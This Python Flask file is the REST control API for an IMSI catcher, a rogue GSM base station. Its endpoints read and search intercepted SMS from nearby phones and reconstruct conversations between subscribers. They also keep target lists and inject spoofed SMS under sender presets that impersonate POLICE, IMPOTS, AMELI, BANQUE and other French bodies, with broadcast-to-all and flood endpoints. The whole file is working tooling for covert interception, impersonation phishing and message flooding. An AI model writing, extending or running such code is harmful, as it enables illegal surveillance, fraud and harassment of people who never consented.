"""REST API for IMSI Catcher control interface"""

from flask import Flask, jsonify, request, Response, send_from_directory, g
from flask_cors import CORS
from pathlib import Path
import json
import logging
from datetime import datetime
from functools import wraps
from typing import Optional
import sqlite3
import os
import sys
import secrets
import hashlib
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.sms_interceptor import SMSInterceptor, get_interceptor
from core.sms_injector import SMSInjector, SMSJob, get_injector
from api.auth import require_auth, audit_log, audit_action, require_role
from api.auth_routes import auth_bp
from api.intrusion_detection import (
    check_request, record_failed_login, get_recent_alerts,
    get_threat_level, check_sql_injection, check_xss
)

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler('imsi_catcher.log', encoding='utf-8')
    ]
)
logger = logging.getLogger(__name__)

app = Flask(__name__)

# CORS whitelist
ALLOWED_ORIGINS = os.environ.get('ALLOWED_ORIGINS', 'https://localhost,https://127.0.0.1').split(',')
CORS(app, supports_credentials=True, origins=ALLOWED_ORIGINS)

# Security headers
@app.after_request
def add_security_headers(response):
    # Prevent clickjacking
    response.headers['X-Frame-Options'] = 'DENY'
    # Prevent MIME sniffing
    response.headers['X-Content-Type-Options'] = 'nosniff'
    # XSS protection
    response.headers['X-XSS-Protection'] = '1; mode=block'
    # Strict Transport Security (HTTPS only)
    response.headers['Strict-Transport-Security'] = 'max-age=31536000; includeSubDomains'
    # Content Security Policy
    response.headers['Content-Security-Policy'] = "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com"
    # Referrer policy
    response.headers['Referrer-Policy'] = 'strict-origin-when-cross-origin'
    # Remove server header (info disclosure)
    response.headers.pop('Server', None)
    # Request ID for tracing
    response.headers['X-Request-ID'] = getattr(g, 'request_id', 'unknown')
    return response

# Request tracking
@app.before_request
def track_request():
    g.request_id = secrets.token_hex(8)
    g.request_start = time.time()
    ip = get_client_ip()

    # IDS checks
    alert = check_request(
        ip=ip,
        username=getattr(g, 'username', None),
        user_agent=request.headers.get('User-Agent'),
        endpoint=request.path
    )

    # Check for injection attacks
    if request.is_json and request.content_length and request.content_length > 0:
        try:
            data = request.get_json(silent=True)
            if data:
                for key, value in data.items():
                    if isinstance(value, str):
                        if check_sql_injection(value) or check_xss(value):
                            logger.warning(f"[{g.request_id}] INJECTION ATTEMPT blocked from {ip}: {key}")
                            return jsonify({'error': 'Invalid input detected'}), 400
        except Exception:
            pass

    logger.info(f"[{g.request_id}] {request.method} {request.path} from {ip}")

@app.after_request
def log_response(response):
    duration = time.time() - getattr(g, 'request_start', time.time())
    logger.info(f"[{getattr(g, 'request_id', '?')}] {response.status_code} in {duration:.3f}s")
    return response

def get_client_ip():
    """Get real client IP behind reverse proxy"""
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    return request.remote_addr

# Generic error handler
@app.errorhandler(Exception)
def handle_exception(e):
    logger.error(f"[{getattr(g, 'request_id', '?')}] Unhandled exception: {str(e)}")
    return jsonify({'error': 'Internal server error'}), 500

@app.errorhandler(404)
def handle_404(e):
    return jsonify({'error': 'Not found'}), 404

@app.errorhandler(405)
def handle_405(e):
    return jsonify({'error': 'Method not allowed'}), 405

# Register auth blueprint
app.register_blueprint(auth_bp)

# Configuration
DB_PATH = os.environ.get('IMSI_DB_PATH', 'imsi_catcher.db')
MSC_HOST = os.environ.get('MSC_HOST', '127.0.0.1')
MSC_PORT = int(os.environ.get('MSC_PORT', '4254'))


def log_operation(operation: str, details: dict):
    """Log operation for audit trail"""
    audit_log(
        getattr(g, 'user_id', None),
        getattr(g, 'username', 'system'),
        operation,
        details=json.dumps(details)
    )



@app.route('/api/v1/intercept/live', methods=['GET'])
@require_auth
def get_live_sms():
    """Get recent intercepted SMS"""
    since = request.args.get('since', '1970-01-01')
    limit = min(int(request.args.get('limit', 100)), 1000)

    interceptor = get_interceptor()
    sms_list = interceptor.get_recent(limit=limit)

    # Filter by timestamp if provided
    if since != '1970-01-01':
        sms_list = [s for s in sms_list if s['timestamp'] > since]

    return jsonify({
        'count': len(sms_list),
        'sms': sms_list
    })


@app.route('/api/v1/intercept/stream', methods=['GET'])
@require_auth
def stream_sms():
    """SSE stream for real-time SMS"""
    def generate():
        interceptor = get_interceptor()
        q = []

        def callback(sms):
            q.append(sms)

        interceptor.register_callback(callback)

        while True:
            if q:
                sms = q.pop(0)
                yield f"data: {json.dumps(sms.__dict__)}\n\n"

    return Response(generate(), mimetype='text/event-stream')


@app.route('/api/v1/intercept/imsi/<imsi>', methods=['GET'])
@require_auth
def get_sms_by_imsi(imsi):
    """Get all SMS for a specific IMSI"""
    limit = min(int(request.args.get('limit', 500)), 2000)

    interceptor = get_interceptor()
    sms_list = interceptor.get_by_imsi(imsi, limit=limit)

    log_operation('QUERY_IMSI', {'imsi': imsi, 'results': len(sms_list)})

    return jsonify({
        'imsi': imsi,
        'count': len(sms_list),
        'sms': sms_list
    })


@app.route('/api/v1/intercept/conversation', methods=['GET'])
@require_auth
def get_conversation():
    """Get conversation between two IMSIs"""
    imsi1 = request.args.get('imsi1')
    imsi2 = request.args.get('imsi2')

    if not imsi1 or not imsi2:
        return jsonify({'error': 'imsi1 and imsi2 required'}), 400

    interceptor = get_interceptor()
    sms_list = interceptor.get_between(imsi1, imsi2)

    return jsonify({
        'participants': [imsi1, imsi2],
        'count': len(sms_list),
        'sms': sms_list
    })


@app.route('/api/v1/intercept/search', methods=['POST'])
@require_auth
def search_sms():
    """Search SMS content"""
    data = request.json or {}
    keyword = data.get('keyword', '')
    limit = min(data.get('limit', 200), 1000)

    if not keyword:
        return jsonify({'error': 'keyword required'}), 400

    interceptor = get_interceptor()
    sms_list = interceptor.search_content(keyword, limit=limit)

    log_operation('SEARCH', {'keyword': keyword, 'results': len(sms_list)})

    return jsonify({
        'keyword': keyword,
        'count': len(sms_list),
        'sms': sms_list
    })


@app.route('/api/v1/intercept/stats', methods=['GET'])
@require_auth
def get_stats():
    """Get interception statistics"""
    interceptor = get_interceptor()
    stats = interceptor.get_stats()

    return jsonify(stats)


@app.route('/api/v1/intercept/export', methods=['POST'])
@require_auth
def export_sms():
    """Export SMS to JSON file"""
    data = request.json or {}
    imsi = data.get('imsi')
    filepath = data.get('filepath', f'/tmp/sms_export_{datetime.now().strftime("%Y%m%d_%H%M%S")}.json')

    interceptor = get_interceptor()
    interceptor.export_json(filepath, imsi=imsi)

    log_operation('EXPORT', {'imsi': imsi, 'filepath': filepath})

    return jsonify({
        'status': 'exported',
        'filepath': filepath
    })



@app.route('/api/v1/targets', methods=['GET'])
@require_auth
def list_targets():
    """List all observed IMSIs"""
    interceptor = get_interceptor()
    targets = interceptor.get_targets()

    return jsonify({
        'count': len(targets),
        'targets': targets
    })


@app.route('/api/v1/targets/<imsi>', methods=['GET'])
@require_auth
def get_target(imsi):
    """Get target details"""
    interceptor = get_interceptor()
    targets = interceptor.get_targets()

    target = next((t for t in targets if t['imsi'] == imsi), None)

    if not target:
        return jsonify({'error': 'Target not found'}), 404

    # Enrich with MSC info
    injector = get_injector(MSC_HOST, MSC_PORT)
    msc_info = injector.get_subscriber_info(imsi)
    target.update(msc_info)

    return jsonify(target)


@app.route('/api/v1/targets/<imsi>/notes', methods=['PUT'])
@require_auth
def update_target_notes(imsi):
    """Update target notes and priority"""
    data = request.json or {}
    notes = data.get('notes', '')
    priority = data.get('priority', 0)

    conn = sqlite3.connect(DB_PATH)
    conn.execute('''
        UPDATE targets SET notes = ?, priority = ? WHERE imsi = ?
    ''', (notes, priority, imsi))
    conn.commit()
    conn.close()

    log_operation('UPDATE_TARGET', {'imsi': imsi, 'notes': notes[:50]})

    return jsonify({'status': 'updated'})


@app.route('/api/v1/targets', methods=['POST'])
@require_auth
def add_target():
    """Add target manually"""
    data = request.json or {}
    imsi = data.get('imsi')

    if not imsi or len(imsi) < 10:
        return jsonify({'error': 'Valid IMSI required (min 10 digits)'}), 400

    imei = data.get('imei', '')
    category = data.get('category', 'watch')
    notes = data.get('notes', '')

    conn = sqlite3.connect(DB_PATH)
    try:
        conn.execute('''
            INSERT INTO targets (imsi, imei, category, notes, first_seen, last_seen, created_at)
            VALUES (?, ?, ?, ?, datetime('now'), datetime('now'), datetime('now'))
        ''', (imsi, imei, category, notes))
        conn.commit()
        target_id = conn.execute('SELECT last_insert_rowid()').fetchone()[0]
    except sqlite3.IntegrityError as e:
        conn.close()
        if 'UNIQUE' in str(e):
            return jsonify({'error': 'IMSI already exists'}), 409
        return jsonify({'error': str(e)}), 400
    conn.close()

    log_operation('ADD_TARGET', {'imsi': imsi, 'category': category})

    return jsonify({'status': 'created', 'id': target_id, 'imsi': imsi}), 201


@app.route('/api/v1/targets/<imsi>', methods=['DELETE'])
@require_auth
def delete_target(imsi):
    """Delete a target"""
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.execute('DELETE FROM targets WHERE imsi = ?', (imsi,))
    deleted = cursor.rowcount
    conn.commit()
    conn.close()

    if deleted == 0:
        return jsonify({'error': 'Target not found'}), 404

    log_operation('DELETE_TARGET', {'imsi': imsi})

    return jsonify({'status': 'deleted', 'imsi': imsi})


@app.route('/api/v1/targets/export', methods=['GET'])
@require_auth
def export_targets():
    """Export targets to CSV"""
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    cursor = conn.execute('SELECT * FROM targets ORDER BY created_at DESC')
    targets = [dict(row) for row in cursor.fetchall()]
    conn.close()

    if not targets:
        return jsonify({'error': 'No targets to export'}), 404

    import io
    import csv
    output = io.StringIO()
    writer = csv.DictWriter(output, fieldnames=targets[0].keys())
    writer.writeheader()
    writer.writerows(targets)

    from flask import Response
    return Response(
        output.getvalue(),
        mimetype='text/csv',
        headers={'Content-Disposition': 'attachment; filename=targets_export.csv'}
    )


@app.route('/api/v1/targets/import', methods=['POST'])
@require_auth
def import_targets():
    """Import targets from CSV"""
    import csv
    import io

    # Check for file upload
    if 'file' in request.files:
        file = request.files['file']
        csv_data = file.read().decode('utf-8')
    else:
        data = request.json or {}
        csv_data = data.get('csv_data', '')

    if not csv_data:
        return jsonify({'error': 'CSV data required'}), 400

    reader = csv.DictReader(io.StringIO(csv_data))

    imported = 0
    errors = []
    conn = sqlite3.connect(DB_PATH)

    for row in reader:
        imsi = row.get('imsi', '').strip()
        if not imsi or len(imsi) < 10:
            errors.append(f"Invalid IMSI: {imsi}")
            continue

        try:
            conn.execute('''
                INSERT OR IGNORE INTO targets (imsi, imei, category, notes, first_seen, created_at)
                VALUES (?, ?, ?, ?, datetime('now'), datetime('now'))
            ''', (
                imsi,
                row.get('imei', ''),
                row.get('category', 'watch'),
                row.get('notes', '')
            ))
            imported += 1
        except Exception as e:
            errors.append(f"Error {imsi}: {str(e)}")

    conn.commit()
    conn.close()

    log_operation('IMPORT_TARGETS', {'imported': imported, 'errors': len(errors)})

    return jsonify({
        'status': 'completed',
        'imported': imported,
        'errors': errors[:10]
    })



@app.route('/api/v1/send', methods=['POST'])
@require_auth
def send_single_sms():
    """Send single SMS"""
    data = request.json or {}

    imsi = data.get('imsi')
    sender = data.get('sender', 'ALERT')
    text = data.get('text')

    if not imsi or not text:
        return jsonify({'error': 'imsi and text required'}), 400

    job = SMSJob(
        dest_imsi=imsi,
        sender_msisdn=sender,
        text=text
    )

    injector = get_injector(MSC_HOST, MSC_PORT)
    injector.connect()
    success = injector.send_sms(job)
    injector.disconnect()

    log_operation('SEND_SMS', {
        'dest_imsi': imsi,
        'sender': sender,
        'text_preview': text[:30],
        'success': success
    })

    return jsonify({
        'status': 'sent' if success else 'failed',
        'job': {
            'dest_imsi': job.dest_imsi,
            'sender': job.sender_msisdn,
            'status': job.status.value,
            'error': job.error
        }
    })


@app.route('/api/v1/broadcast', methods=['POST'])
@require_auth
def broadcast_sms():
    """Broadcast SMS to multiple IMSIs"""
    data = request.json or {}

    imsi_list = data.get('imsi_list', [])
    sender = data.get('sender', 'ALERT')
    message = data.get('message')

    if not imsi_list or not message:
        return jsonify({'error': 'imsi_list and message required'}), 400

    # Limit to prevent VTY buffer overflow
    if len(imsi_list) > 10000:
        return jsonify({'error': 'Max 10000 targets per broadcast'}), 400

    injector = get_injector(MSC_HOST, MSC_PORT)
    result = injector.broadcast(imsi_list, sender, message)

    log_operation('BROADCAST', {
        'target_count': len(imsi_list),
        'sender': sender,
        'message_preview': message[:30],
        'sent': result.sent,
        'failed': result.failed
    })

    return jsonify({
        'status': result.status,
        'total': result.total,
        'sent': result.sent,
        'failed': result.failed,
        'broadcast_id': result.id
    })


@app.route('/api/v1/broadcast/all', methods=['POST'])
@require_auth
def broadcast_all_targets():
    """Broadcast SMS to all observed IMSIs"""
    data = request.json or {}

    sender = data.get('sender', 'ALERT')
    message = data.get('message')
    min_priority = data.get('min_priority', 0)

    if not message:
        return jsonify({'error': 'message required'}), 400

    # Get all target IMSIs
    interceptor = get_interceptor()
    targets = interceptor.get_targets()

    imsi_list = [t['imsi'] for t in targets if t.get('priority', 0) >= min_priority]

    if not imsi_list:
        return jsonify({'error': 'No targets found'}), 404

    injector = get_injector(MSC_HOST, MSC_PORT)
    result = injector.broadcast(imsi_list, sender, message)

    log_operation('BROADCAST_ALL', {
        'target_count': len(imsi_list),
        'sent': result.sent
    })

    return jsonify({
        'status': result.status,
        'total': result.total,
        'sent': result.sent,
        'failed': result.failed
    })


@app.route('/api/v1/flood', methods=['POST'])
@require_auth
def flood_target():
    """Flood SMS to single target (stress test)"""
    data = request.json or {}

    imsi = data.get('imsi')
    sender = data.get('sender', 'TEST')
    message = data.get('message', 'Test')
    count = min(data.get('count', 100), 10000)

    if not imsi:
        return jsonify({'error': 'imsi required'}), 400

    injector = get_injector(MSC_HOST, MSC_PORT)
    result = injector.flood(imsi, sender, message, count)

    log_operation('FLOOD', {
        'target_imsi': imsi,
        'count': count,
        'sent': result.sent
    })

    return jsonify({
        'status': result.status,
        'total': result.total,
        'sent': result.sent,
        'failed': result.failed
    })



@app.route('/api/v1/send/schedule', methods=['POST'])
@require_auth
def schedule_sms():
    """Schedule delayed SMS"""
    data = request.json or {}

    imsi = data.get('imsi')
    sender = data.get('sender', 'ALERT')
    text = data.get('text')
    delay = data.get('delay_seconds')
    scheduled = data.get('scheduled_time')

    if not imsi or not text:
        return jsonify({'error': 'imsi and text required'}), 400

    job = SMSJob(
        dest_imsi=imsi,
        sender_msisdn=sender,
        text=text
    )

    injector = get_injector(MSC_HOST, MSC_PORT)

    if scheduled:
        from datetime import datetime as dt
        scheduled_dt = dt.fromisoformat(scheduled.replace('Z', '+00:00'))
        injector.schedule(job, scheduled_time=scheduled_dt)
    elif delay:
        injector.schedule(job, delay_seconds=float(delay))
    else:
        return jsonify({'error': 'delay_seconds or scheduled_time required'}), 400

    log_operation('SCHEDULE_SMS', {
        'dest_imsi': imsi,
        'scheduled': scheduled or f'+{delay}s'
    })

    return jsonify({
        'status': 'scheduled',
        'job_id': job.id,
        'scheduled_time': str(job.scheduled_time)
    })


@app.route('/api/v1/send/long', methods=['POST'])
@require_auth
def send_long_sms():
    """Send long SMS (auto multipart)"""
    data = request.json or {}

    imsi = data.get('imsi')
    sender = data.get('sender', 'ALERT')
    text = data.get('text')

    if not imsi or not text:
        return jsonify({'error': 'imsi and text required'}), 400

    job = SMSJob(
        dest_imsi=imsi,
        sender_msisdn=sender,
        text=text
    )

    injector = get_injector(MSC_HOST, MSC_PORT)
    injector.connect()
    jobs = injector.send_long_sms(job)
    injector.disconnect()

    log_operation('SEND_LONG_SMS', {
        'dest_imsi': imsi,
        'parts': len(jobs),
        'chars': len(text)
    })

    return jsonify({
        'status': 'sent',
        'parts': len(jobs),
        'results': [{'id': j.id, 'status': j.status.value} for j in jobs]
    })



from core.sms_injector import get_template_manager, SMSTemplate

@app.route('/api/v1/templates', methods=['GET'])
@require_auth
def list_templates():
    """List all templates"""
    category = request.args.get('category')
    tm = get_template_manager()
    templates = tm.list_all(category)

    return jsonify({
        'count': len(templates),
        'templates': [
            {
                'id': t.id,
                'name': t.name,
                'content': t.content,
                'category': t.category,
                'variables': t.variables,
                'usage_count': t.usage_count
            }
            for t in templates
        ]
    })


@app.route('/api/v1/templates', methods=['POST'])
@require_auth
def create_template():
    """Create new template"""
    data = request.json or {}

    name = data.get('name')
    content = data.get('content')

    if not name or not content:
        return jsonify({'error': 'name and content required'}), 400

    tm = get_template_manager()
    template_id = tm.create(
        name=name,
        content=content,
        category=data.get('category', 'general'),
        variables=data.get('variables', [])
    )

    if template_id < 0:
        return jsonify({'error': 'Template name already exists'}), 409

    log_operation('CREATE_TEMPLATE', {'name': name})

    return jsonify({'status': 'created', 'id': template_id}), 201


@app.route('/api/v1/templates/<int:template_id>', methods=['DELETE'])
@require_auth
def delete_template(template_id):
    """DELETE /api/v1/templates/{id}"""
    tm = get_template_manager()

    if tm.delete(template_id):
        return jsonify({'status': 'deleted'})
    return jsonify({'error': 'Template not found'}), 404


@app.route('/api/v1/templates/<int:template_id>/render', methods=['POST'])
@require_auth
def render_template(template_id):
    """Render template with variables"""
    data = request.json or {}
    tm = get_template_manager()

    rendered = tm.render(template_id=template_id, **data)

    if not rendered:
        return jsonify({'error': 'Template not found'}), 404

    return jsonify({'rendered': rendered})


@app.route('/api/v1/templates/seed', methods=['POST'])
@require_auth
@require_role('admin')
def seed_templates():
    """Seed default templates"""
    tm = get_template_manager()
    tm.seed_defaults()
    return jsonify({'status': 'seeded'})



@app.route('/api/v1/subscribers', methods=['GET'])
@require_auth
def list_subscribers():
    """List subscribers connected to MSC"""
    injector = get_injector(MSC_HOST, MSC_PORT)
    injector.connect()
    subs = injector.list_subscribers()
    injector.disconnect()

    return jsonify({
        'count': len(subs),
        'subscribers': subs
    })


@app.route('/api/v1/health', methods=['GET'])
def health_check():
    """Health check endpoint (no auth)"""
    return jsonify({
        'status': 'ok',
        'timestamp': datetime.utcnow().isoformat()
    })


@app.route('/api/v1/security/status', methods=['GET'])
@require_auth
@require_role('admin')
def security_status():
    """
    GET /api/v1/security/status
    Security dashboard for admins - threat level and recent alerts
    """
    alerts = get_recent_alerts(60)

    return jsonify({
        'threat_level': get_threat_level(),
        'alerts_last_hour': len(alerts),
        'alerts_by_severity': {
            'critical': sum(1 for a in alerts if a['severity'] == 'CRITICAL'),
            'high': sum(1 for a in alerts if a['severity'] == 'HIGH'),
            'medium': sum(1 for a in alerts if a['severity'] == 'MEDIUM'),
            'low': sum(1 for a in alerts if a['severity'] == 'LOW')
        },
        'recent_alerts': alerts[:20],
        'timestamp': datetime.utcnow().isoformat()
    })



WEB_DIR = Path(__file__).parent.parent / 'web'

@app.route('/')
def index():
    """Redirect to login"""
    return send_from_directory(WEB_DIR, 'login.html')

@app.route('/login')
def login_page():
    """Serve login page"""
    return send_from_directory(WEB_DIR, 'login.html')

@app.route('/dashboard')
def dashboard():
    """Serve main dashboard"""
    return send_from_directory(WEB_DIR, 'dashboard.html')


@app.route('/static/<path:filename>')
def static_files(filename):
    """Serve static files"""
    return send_from_directory(WEB_DIR / 'static', filename)


@app.route('/api/v1/config', methods=['GET'])
@require_auth
def get_config():
    """Get current configuration"""
    return jsonify({
        'msc_host': MSC_HOST,
        'msc_port': MSC_PORT,
        'db_path': DB_PATH
    })



from core.sms_injector import get_sim_manager, SIMProfile

@app.route('/api/v1/sim', methods=['GET'])
@require_auth
def list_sim_profiles():
    """List all SIM profiles"""
    active_only = request.args.get('active', 'true').lower() == 'true'
    sm = get_sim_manager()
    profiles = sm.list_all(active_only=active_only)

    return jsonify({
        'count': len(profiles),
        'profiles': [
            {
                'imsi': p.imsi,
                'msisdn': p.msisdn,
                'imei': p.imei,
                'operator': p.operator,
                'country': p.country,
                'notes': p.notes,
                'created_at': p.created_at
            }
            for p in profiles
        ]
    })


@app.route('/api/v1/sim/<imsi>', methods=['GET'])
@require_auth
def get_sim_profile(imsi):
    """Get SIM profile by IMSI"""
    sm = get_sim_manager()
    profile = sm.get(imsi)

    if not profile:
        return jsonify({'error': 'SIM profile not found'}), 404

    return jsonify({
        'imsi': profile.imsi,
        'msisdn': profile.msisdn,
        'imei': profile.imei,
        'operator': profile.operator,
        'country': profile.country,
        'notes': profile.notes,
        'created_at': profile.created_at
    })


@app.route('/api/v1/sim', methods=['POST'])
@require_auth
def create_sim_profile():
    """Create or update SIM profile"""
    data = request.json or {}

    imsi = data.get('imsi')
    if not imsi or len(imsi) < 10:
        return jsonify({'error': 'Valid IMSI required'}), 400

    profile = SIMProfile(
        imsi=imsi,
        msisdn=data.get('msisdn', ''),
        imei=data.get('imei', ''),
        operator=data.get('operator', ''),
        country=data.get('country', ''),
        notes=data.get('notes', '')
    )

    sm = get_sim_manager()
    profile_id = sm.add_or_update(profile)

    log_operation('CREATE_SIM_PROFILE', {'imsi': imsi})

    return jsonify({'status': 'created', 'id': profile_id, 'imsi': imsi}), 201


@app.route('/api/v1/sim/<imsi>', methods=['DELETE'])
@require_auth
def delete_sim_profile(imsi):
    """DELETE /api/v1/sim/{imsi}"""
    sm = get_sim_manager()

    if sm.delete(imsi):
        log_operation('DELETE_SIM_PROFILE', {'imsi': imsi})
        return jsonify({'status': 'deleted'})
    return jsonify({'error': 'SIM profile not found'}), 404


@app.route('/api/v1/sim/lookup/msisdn/<msisdn>', methods=['GET'])
@require_auth
def lookup_sim_by_msisdn(msisdn):
    """Lookup SIM profile by phone number"""
    sm = get_sim_manager()
    profile = sm.get_by_msisdn(msisdn)

    if not profile:
        return jsonify({'error': 'No SIM found for this MSISDN'}), 404

    return jsonify({
        'imsi': profile.imsi,
        'msisdn': profile.msisdn,
        'imei': profile.imei,
        'operator': profile.operator,
        'country': profile.country
    })



from core.sms_injector import get_shortcode_manager

@app.route('/api/v1/shortcodes', methods=['GET'])
@require_auth
def list_shortcodes():
    """List all shortcodes"""
    scm = get_shortcode_manager()
    shortcodes = scm.list_all()

    return jsonify({
        'count': len(shortcodes),
        'shortcodes': shortcodes
    })


@app.route('/api/v1/shortcodes', methods=['POST'])
@require_auth
def create_shortcode():
    """Create custom shortcode"""
    data = request.json or {}

    code = data.get('code')
    name = data.get('name')

    if not code or not name:
        return jsonify({'error': 'code and name required'}), 400

    if not code.isdigit() or not (4 <= len(code) <= 6):
        return jsonify({'error': 'Shortcode must be 4-6 digits'}), 400

    scm = get_shortcode_manager()
    shortcode_id = scm.add(
        code=code,
        name=name,
        description=data.get('description', ''),
        category=data.get('category', 'custom')
    )

    if shortcode_id < 0:
        return jsonify({'error': 'Shortcode already exists'}), 409

    log_operation('CREATE_SHORTCODE', {'code': code, 'name': name})

    return jsonify({'status': 'created', 'id': shortcode_id}), 201


@app.route('/api/v1/shortcodes/<code>', methods=['DELETE'])
@require_auth
def delete_shortcode(code):
    """DELETE /api/v1/shortcodes/{code}"""
    scm = get_shortcode_manager()

    if scm.delete(code):
        return jsonify({'status': 'deleted'})
    return jsonify({'error': 'Shortcode not found'}), 404



from core.sms_injector import SenderID, SenderIDType

@app.route('/api/v1/sender/validate', methods=['POST'])
@require_auth
def validate_sender_id():
    """Validate a Sender ID"""
    data = request.json or {}

    value = data.get('value')
    sid_type = data.get('type')

    if not value:
        return jsonify({'error': 'value required'}), 400

    try:
        if sid_type:
            sender = SenderID(value=value, type=SenderIDType(sid_type))
        else:
            sender = SenderID.auto_detect(value)

        return jsonify({
            'valid': True,
            'value': sender.value,
            'type': sender.type.value,
            'max_length': 11 if sender.type == SenderIDType.ALPHANUMERIC else 15
        })
    except ValueError as e:
        return jsonify({
            'valid': False,
            'error': str(e)
        }), 400


@app.route('/api/v1/sender/presets', methods=['GET'])
@require_auth
def list_sender_presets():
    """List preset Sender IDs"""
    presets = [
        {'value': 'ALERT', 'type': 'alphanumeric', 'category': 'official'},
        {'value': 'POLICE', 'type': 'alphanumeric', 'category': 'official'},
        {'value': 'IMPOTS', 'type': 'alphanumeric', 'category': 'official'},
        {'value': 'AMELI', 'type': 'alphanumeric', 'category': 'official'},
        {'value': 'LAPOSTE', 'type': 'alphanumeric', 'category': 'service'},
        {'value': 'BANQUE', 'type': 'alphanumeric', 'category': 'finance'},
        {'value': 'VERIFICATION', 'type': 'alphanumeric', 'category': 'security'},
        {'value': 'ALERTE', 'type': 'alphanumeric', 'category': 'emergency'},
        {'value': '36100', 'type': 'shortcode', 'category': 'service'},
        {'value': '114', 'type': 'shortcode', 'category': 'emergency'},
    ]

    return jsonify({'presets': presets})



@app.route('/api/v1/osmocom/status', methods=['GET'])
@require_auth
def osmocom_status():
    """Get Osmocom components status"""
    import subprocess

    def check_service(name):
        try:
            result = subprocess.run(
                ['systemctl', 'is-active', name],
                capture_output=True, text=True, timeout=2
            )
            return 'running' if result.returncode == 0 else 'stopped'
        except (subprocess.SubprocessError, OSError, FileNotFoundError):
            return 'unknown'

    # Read ARFCN from config if available
    arfcn = '100'  # Default
    tx_atten = '10'
    try:
        with open('/etc/osmocom/osmo-bsc.cfg', 'r') as f:
            for line in f:
                if 'arfcn' in line.lower():
                    parts = line.strip().split()
                    if len(parts) >= 2:
                        arfcn = parts[-1]
        with open('/etc/osmocom/osmo-trx-lms.cfg', 'r') as f:
            for line in f:
                if 'tx-atten' in line.lower():
                    parts = line.strip().split()
                    if len(parts) >= 2:
                        tx_atten = parts[-1]
    except (IOError, OSError, ValueError):
        pass

    # Get subscriber count
    try:
        injector = get_injector(MSC_HOST, MSC_PORT)
        injector.connect()
        subs = injector.list_subscribers()
        injector.disconnect()
        sub_count = len(subs)
    except Exception:
        sub_count = 0

    return jsonify({
        'hlr': check_service('osmo-hlr'),
        'msc': check_service('osmo-msc'),
        'bsc': check_service('osmo-bsc'),
        'bts': check_service('osmo-bts'),
        'trx': check_service('osmo-trx-lms'),
        'mgw': check_service('osmo-mgw'),
        'arfcn': arfcn,
        'tx_power': '23',  # From config
        'tx_atten': tx_atten,
        'subscribers': sub_count
    })



@app.errorhandler(404)
def not_found(e):
    return jsonify({'error': 'Not found'}), 404


@app.errorhandler(500)
def server_error(e):
    logger.error(f"Server error: {e}")
    return jsonify({'error': 'Internal server error'}), 500


def run_api(host='0.0.0.0', port=5000, debug=False):
    """Start API server"""
    logger.info(f"Starting API server on {host}:{port}")
    app.run(host=host, port=port, debug=debug, threaded=True)


if __name__ == '__main__':
    run_api(debug=True)
